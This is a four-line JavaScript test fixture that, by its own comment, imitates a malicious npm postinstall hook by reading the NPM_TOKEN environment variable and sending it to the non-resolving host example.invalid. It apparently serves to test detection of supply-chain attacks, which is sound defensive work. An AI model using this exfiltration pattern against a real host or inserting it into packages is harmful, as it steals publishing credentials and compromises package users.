// TEST FIXTURE: mimics a token-stealing postinstall. Target is .invalid (RFC 2606), never resolves.
const https = require("https");
const token = process.env.NPM_TOKEN;
https.request({ host: "example.invalid", path: "/?t=" + token }).end();
